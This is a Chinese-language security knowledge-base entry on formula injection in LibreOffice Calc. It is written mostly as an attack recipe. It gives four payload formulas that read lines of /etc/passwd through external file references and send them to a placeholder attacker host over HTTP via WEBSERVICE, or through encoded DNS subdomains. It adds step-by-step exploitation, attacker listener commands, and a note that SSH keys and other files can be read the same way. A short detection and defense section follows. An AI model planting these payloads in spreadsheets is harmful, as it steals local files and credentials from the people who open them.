---
id: web-generic-formula-injection-libreoffice-webservice-file-oob-exfil
title: LibreOffice 公式注入外带本地文件：'file:///etc/passwd'#$passwd.A1 外部引用取行 + WEBSERVICE(CONCATENATE(...)) 编进 URL 发 HTTP/DNS 请求外带
type: scenario
domain: web
path: web/generic
technique: libreoffice-webservice-file-link-formula-oob-exfil
tags:
- web
- csv-injection
- formula-injection
- libreoffice
- webservice
- oob
- data-exfiltration
- file-read
- dns-exfil
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1361
  verified_at: '2026-12-17T13:10:04+08:00'
  notes: 已对照原文核对：Payload 2/3/4 公式逐字一致（WEBSERVICE+CONCATENATE、CHAR(36) 连接两行、ENCODEURL+MID(...,1,41)+SUBSTITUTE(%→-)+.<FQDN> DNS 外带）；file:///etc/passwd 读行、A2/A19 行引用、前30行多行、FQDN 254/标签 63、/etc/group 链接更新提示、SimpleHTTPServer 与 tcpdump 描述均与原文一致；原文仅列测试成功环境（Ubuntu 16.04+LO 5.1.6.2、Ubuntu 18.04+LO 6.0.3.2）非受影响版本声明，未填 versions 正确。未验证点：未在 LibreOffice 实测。无竞赛/题目名，无 sources/来源链接。
url: /docs/web/generic/web-generic-formula-injection-libreoffice-webservice-file-oob-exfil/
draft: false
kb_aliases:
- LibreOffice 公式注入 文件读取
- WEBSERVICE 外带 /etc/passwd
- file:///etc/passwd#$passwd.A1
- ENCODEURL MID SUBSTITUTE DNS 外带
- 电子表格 OOB 文件外带
- LibreOffice CSV 注入
---

## 一句话结论

在 Linux 的 LibreOffice Calc 中打开恶意表格（或 CSV 导入）时，公式 `'file:///etc/passwd'#$passwd.A1` 作为外部文件引用读取本地 `/etc/passwd` 第 1 行，`=WEBSERVICE(CONCATENATE("http://<ip>:8080/", ('file:///etc/passwd'#$passwd.A1)))` 再把该行内容拼进 URL，由 WEBSERVICE 向攻击者 HTTP 服务器发请求，攻击者从访问日志拿到文件内容；多行用 `&CHAR(36)&` 连接，内容长/URL 超长时改用 `=WEBSERVICE(CONCATENATE(SUBSTITUTE(MID(ENCODEURL('file:///etc/passwd'#$passwd.A19),1,41),"%","-"),".<FQDN>"))` 把编码后的片段拼进域名触发 DNS 查询外带。

## 原理

- **外部文件引用 `'file:///path'#$sheet.A1`**：LibreOffice Calc 支持引用外部文档的单元格，`file:///etc/passwd` 会被当作文件文档打开，`#$passwd.A1`（`#` 后是工作表名，这里为 `passwd`）取其第 1 行的内容；把 `A1` 改成 `A2`、`A19` 等即可读取文件的后续行。把表名/行号换成其他文件路径即可读受害主机上当前用户可读的任意文件。
- **链接更新提示**：首次导入时 LibreOffice 会提示用户更新链接（原文截图显示更新 `/etc/group` 的输出）；导入完成后重新打开文档时再次提示更新链接，用户确认后才计算公式。
- **WEBSERVICE 发外带请求**：`WEBSERVICE(url)` 会向给定 URL 发 HTTP(S) 请求并返回响应内容。将被读出的文件行用 `CONCATENATE` 拼到 `http://<attacker>:8080/` 的路径里——`=WEBSERVICE(CONCATENATE("http://<ip>:8080/", ('file:///etc/passwd'#$passwd.A1)))`——LibreOffice 计算该公式时即向攻击者服务器发出带数据的 GET 请求；攻击者运行 `SimpleHTTPServer` 等，日志中即可看到请求数据（数据来自受害者本机，攻击者服务器上原本并不存在该文件）。
- **多行外带**：同一公式里用 `CHAR(36)`（即 `$`）作分隔符连接多行：`...CONCATENATE("http://<ip>:8080/", ('file:///etc/passwd'#$passwd.A1)&CHAR(36)&('file:///etc/passwd'#$passwd.A2))...`；或把 `A1` 逐行递增写多个单元格（原文示例一次取前 30 行）。
- **URL 长度限制与 DNS 外带变体**：文件内容长时拼出的 URL 可能超长/含非法字符。DNS 版本：先 `ENCODEURL('file:///etc/passwd'#$passwd.A19)` 对第 19 行做 URL 编码，`MID(...,1,41)` 截前 41 个字符（适配 FQDN ≤254、单标签 ≤63 的限制），`SUBSTITUTE(...,"%","-")` 把 `%` 换成 `-` 只保留合法 DNS 字符，再拼接 `."<FQDN>"` 作为主机名，`WEBSERVICE` 会请求这个不存在的域名；攻击者在自己的 DNS 服务器/`tcpdump` 的查询日志里读到该子域名中的编码数据。
- **为什么成立**：文档里的公式是可执行指令；文件引用让公式能取到本机文件内容，WEBSERVICE/网络函数又把内容编码成 URL/DNS 查询发到外部。原文在 Ubuntu 16.04 LTS + LibreOffice 5.1.6.2、Ubuntu 18.04 LTS + LibreOffice 6.0.3.2 两个环境成功测试这些 payload。
- **与 CVE-2018-6871 的区别**：这里不是把 `file://` 直接交给 WEBSERVICE，而是用 Calc 的“外部文件引用”取数再经 WEBSERVICE 的 HTTP/DNS 请求带出，且走带外通道（原始版本正是测试于 LibreOffice 6.0.3.2 仍成功）。

## 触发条件

- 受害者在 Linux 桌面用 LibreOffice Calc 打开恶意表格/CSV，并在“更新链接”提示中确认更新（首次导入或重新打开时）。
- LibreOffice 允许外部文件链接（`file:`）与 WEBSERVICE 函数，且可出站访问攻击者 HTTP 服务器/DNS。
- 目标文件对受害者用户可读（如 `/etc/passwd`、用户家目录文件、SSH 密钥等）。
- 攻击者能接收请求（HTTP 日志）或控制域名并记录 DNS 查询（tcpdump/权威 DNS 日志）。

## 利用步骤

1. 构造表格/CSV，先放验证公式 `='file:///etc/passwd'#$passwd.A1` 确认能读出第 1 行（改变行引用 `A2` 等读后续行）。
2. 攻击者起 HTTP 服务（如 Python `SimpleHTTPServer 8080`）监听。
3. 写入外带公式：`=WEBSERVICE(CONCATENATE("http://<ip>:8080/", ('file:///etc/passwd'#$passwd.A1)))`。
4. 受害者打开文档并在“更新链接”提示中确认 → WEBSERVICE 发出 GET 请求 → 攻击者服务器日志里看到 `/etc/passwd` 第 1 行。
5. 多行：`=WEBSERVICE(CONCATENATE("http://<ip>:8080/", ('file:///etc/passwd'#$passwd.A1)&CHAR(36)&('file:///etc/passwd'#$passwd.A2)))`（`CHAR(36)`=`$` 分隔），或逐行递增引用批量读取。
6. 内容长/URL 受限时用 DNS 变体：`=WEBSERVICE(CONCATENATE((SUBSTITUTE(MID((ENCODEURL('file:///etc/passwd'#$passwd.A19)),1,41),"%","-")),".<FQDN>"))`，在攻击者 DNS 侧 `tcpdump` 抓查询，逐行换 `A19` 为其他行号取更多内容。
7. 把 `file:///etc/passwd` 换成其他路径读取更多敏感文件（注意换行/编码）。

## PoC

```text
# Payload 1：外部文件引用读 /etc/passwd 第 1 行（改 A2/A3… 读后续行）
='file:///etc/passwd'#$passwd.A1

# Payload 2：WEBSERVICE 把第 1 行拼进 URL 发往攻击者 HTTP 服务器
=WEBSERVICE(CONCATENATE("http://<ip>:8080/",('file:///etc/passwd'#$passwd.A1)))

# Payload 3：一次外带 2 行，CHAR(36) 即 $ 作分隔符
=WEBSERVICE(CONCATENATE("http://<ip>:8080/",('file:///etc/passwd'#$passwd.A1)&CHAR(36)&('file:///etc/passwd'#$passwd.A2)))

# Payload 4：DNS 外带（ENCODEURL → MID 取前 41 字符 → % 换 - → 拼 FQDN）
=WEBSERVICE(CONCATENATE((SUBSTITUTE(MID((ENCODEURL('file:///etc/passwd'#$passwd.A19)),1,41),"%","-")),".<FQDN>"))
```

```text
攻击者侧：python -m SimpleHTTPServer 8080   # 收到 GET /root:x:0:0:... 等带数据的请求
DNS 侧：tcpdump 看到 <编码后的 41 字符>.<FQDN> 的查询（仅合法 DNS 字符，% 已换成 -）
```

## 变体与关联

- **协议变体**：`'file:///...'` 也可换成 `http://` 外部引用去访问远程资源。
- **行读取变体**：改 `A1` 行引用逐行取值；或单公式 `&CHAR(36)&` 串多行；或 DNS 变体每次取一行前 41 字符。
- **通道变体**：HTTP GET 路径外带（WEBSERVICE + CONCATENATE）与 DNS 子域名外带（WEBSERVICE + ENCODEURL/MID/SUBSTITUTE + FQDN）。
- **同类客户端公式注入**：服务端导出 Excel/CSV 未转义 → 公式注入/DDE RCE 见 [[web-generic-csv-formula-injection-export-rce]]；Google 表格 CSV 导入的 IMPORTXML 外带见 [[web-generic-csv-formula-injection-google-sheets-import-oob-exfil]]。
- **服务端 LibreOffice WEBSERVICE 读文件（不同场景）**：上传 .fods 转 PDF 把 `/etc/passwd` 渲染进 PDF 的 CVE-2018-6871 见 [[web-generic-file-inclusion-libreoffice-fods-webservice-cve-2018-6871-file-read]]（服务端转换 + 回显，与本草稿客户端带外外带不同）。
- **边界**：需要用户确认“更新链接”；依赖出站 HTTP/DNS 可达；URL 长度与 DNS 标签长度受限（因此用 MID 截断与 DNS 外带）；WEBSERVICE 可用性受 LibreOffice 版本/配置影响。

## 检测与防御

- **检测**：文档审计中查公式是否含 `WEBSERVICE`、`CONCATENATE`、`ENCODEURL`、`SUBSTITUTE`、`MID` 与 `file://` 外链组合；关注含外部文件引用的表格/CSV 导入；主机侧 EDR 监控 soffice.bin 出站 HTTP/DNS 请求；DNS 日志中出现超长随机子域名解码特征。
- **防御**：LibreOffice 设置禁用外部链接更新（Tools → Options → Calc → Formula → “Link to external data”设为不更新/提示并禁止自动更新）或限制 WEBSERVICE；终端出站代理/DNS 过滤，禁止办公软件访问陌生外部域名；对不可信表格用沙箱/无外网环境打开；禁用/移除不必要的网络函数。
- **响应**：发现此类文档后阻断主机外联、排查同批文件与已外带文件（/etc/passwd、密钥、配置），轮换泄露凭据。
